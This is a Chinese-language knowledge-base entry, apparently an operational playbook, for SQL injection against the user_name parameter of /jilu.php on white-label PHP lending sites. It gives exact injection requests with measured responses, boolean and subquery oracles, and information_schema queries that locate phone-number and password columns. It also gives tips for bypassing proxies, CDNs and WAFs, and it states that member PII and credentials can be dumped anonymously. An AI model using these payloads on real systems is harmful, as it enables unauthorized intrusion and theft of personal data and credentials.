# /jilu.php?user_name= 报错型 + 布尔盲注 SQL 注入（实测样板）

## 0. 目标形态
- 借呗/资金盘类 PHP 白标站，`/jilu.php` 服务端渲染两张表：借款（`s=jiekuan`）、还款（`s=huankuan`），一页 10 行。
- 参数语义：
  - `user_name=<账号>` → 按账号过滤（正常业务态，假账号返回「总记录：0」）；
  - 不带参 → 全量列表（另一条 BFLA 面，另见 kb `php-jilu-php-no-param-unauth-full-loan-repayment-list-pagina`）；
  - `pageNo=<n>`、`s=jiekuan|huankuan` → 翻页与选表。
- 同族入口：`/ajax.php?act=chaxun`、`/ajax.php?act=vip`、`/jiekuan.php`、`/huankuan.php`。
- 页面有两个「总记录：<数>」渲染点（借款表、还款表），这是最好的布尔信号——无需关心 HTML 结构。

## 1. 前置
- 目标 80/443 可达；解析异常用 `--resolve <域名>:443:<源站IP>` 钉源站。
- 零账号 / 零 Cookie / 零 Token / 无验证码（服务端下发 PHPSESSID，可不回传）。
- 目标 `display_errors=On` → 报错原文与绝对路径直接可见。
- 执行机若挂系统代理：必须 `curl --noproxy '*'`（否则代理/挑战页制造假 200、正文无「总记录」）。
- 请求串行 ≥2s；只发只读 SELECT。

## 2. 四条定标请求（缺一不可）

### 2.1 基线（正常过滤态）
```
GET /jilu.php?user_name=zz_no_such_user_9 HTTP/1.1
Host: <host>
User-Agent: <UA>
```
实测：`HTTP/2 200`、`Content-Length: 8815`、正文「总记录：0」。
先记下这个体积与数值，后面全部与它对比。

### 2.2 单引号 → 报错外泄（证明原样拼接）
```
GET /jilu.php?user_name=zz_no_such_user_9%27 HTTP/1.1
Host: <host>
```
实测：`HTTP/2 200`、`Content-Length: 152`（体积骤降），正文：
```
<b>Fatal error</b>:  Call to a member function fetchAll() on a non-object in
<b>/www/wwwroot/<site>/jilu.php</b> on line <b>39</b>
```
= 查询失败后仍对 false 调 fetchAll（PHP 5/7 下），同时把**绝对路径 + 行号**送给了攻击者。

### 2.3 布尔恒真
```
GET /jilu.php?user_name=zz_no_such_user_9%27%20OR%20%271%27%3D%271 HTTP/1.1
```
实测：`200`、`Content-Length: 15953`、两个总记录均为全站大数（本例 242011 / 636213）。

### 2.4 布尔恒假
```
GET /jilu.php?user_name=zz_no_such_user_9%27%20OR%20%271%27%3D%272 HTTP/1.1
```
实测：`200`、`Content-Length: 8815`、「总记录：0」——与基线逐字节同级。

2.3 / 2.4 的「全量大数 ↔ 0」二分稳定可复现，排除报错/渲染巧合。

## 3. 子查询 oracle 自检
```
user_name=zz_no_such_user_9' OR (SELECT 1)=1 OR '1'='2
user_name=zz_no_such_user_9' OR (SELECT 1)=2 OR '1'='2
user_name=zz_no_such_user_9' OR (SELECT COUNT(*) FROM information_schema.columns
          WHERE table_schema=database() AND column_name IN ('zzqqxx_no_such_col_24348'))>0 OR '1'='2
```
判据：(SELECT 1)=1 → TRUE（大数）；(SELECT 1)=2 → FALSE（0）；不存在列名的负控 → FALSE。
负控必跑，这是排除「任何子查询都返回 TRUE」类假阳性的关键。

## 4. 读 schema（只到结构层，不取行）
- 当前库名形态：`(SELECT database()) LIKE '%<关键词>%'` → TRUE
- 手机号类列：`column_name IN ('mobile','phone','tel')` → 存在
- 口令类列：`column_name IN ('password','passwd','pwd','pass','userpass','paypwd','mima')` → 存在
- 会员表形态（同表同时含两类列，证明可支撑手机号/口令数据面）：
```sql
(SELECT COUNT(*) FROM information_schema.columns a
 JOIN information_schema.columns b ON a.table_name=b.table_name
 WHERE a.table_schema=database() AND b.table_schema=database()
   AND a.column_name IN ('mobile','phone','tel')
   AND b.column_name IN ('password','passwd','pwd','pass','userpass','paypwd','mima'))>0
```
全部以 `OR <expr> OR '1'='2` 包裹，靠「总记录 + Content-Length 双信号」判真假。

## 5. 判据汇总
三条同时成立才算注入成立：
1. 单引号使体积骤降并出现 PHP Fatal（原样拼接 + 报错外泄）；
2. `OR '1'='1'` 与 `OR '1'='2'` 在总记录上产生「全站大数 ↔ 0」稳定分叉；
3. 子查询 oracle 的 `(SELECT 1)=1/=2` 与不存在列名负控给出 TRUE/FALSE/FALSE 的正确三态。

## 6. 失败常见原因
1. 走了本机 mitm 代理 → 全站同态、正文无「总记录」：加 `--noproxy '*'`；
2. 域名被 CDN / 脏解析指走 → `--resolve` 钉源站 IP；
3. `display_errors=Off` → 看不到 Fatal，只能靠布尔二分；
4. 站群变体把参数改名（不是 user_name）→ 先抓页面表单/链接确认真实参数名；
5. `OR` 等关键字被 WAF 整拦（`403|1200` + 正文「网站防火墙」）→ 参考 kb 宝塔 WAF 条目做编码绕过，别把它当"无注入"；
6. 所选账号本身有大量记录 → 基线不为 0，换一个必然无记录的假账号做基线。

## 7. 影响与定性边界
- 匿名、零凭据即可对全站借还款数据执行任意只读 SQL ⇒ 可整体拖取会员手机号/口令数据面。
- 已确认（未取行）：库名含站点关键词；存在手机号类列、口令类列，且存在同一张表同时含二者的会员表。
- 与同族条目分工：
  - `/jilu.php` 不带参 = 全站流水导出（BFLA，kb `php-jilu-php-no-param-unauth-full-loan-repayment-list-pagina`）；
  - `/ajax.php?act=chaxun` = 单会员额度读取（kb `php-ajax-act-chaxun-unauth-member-quota-and-account-oracle`）；
  - **本条** = `user_name` 的 SQL 注入，能把「读页面」升级为「读库」，量级到 PII/凭据面。
- 只读验证；**绝不**调用 `/jiekuan.php`、`/huankuan.php` 等提交类动作（会改资金状态）。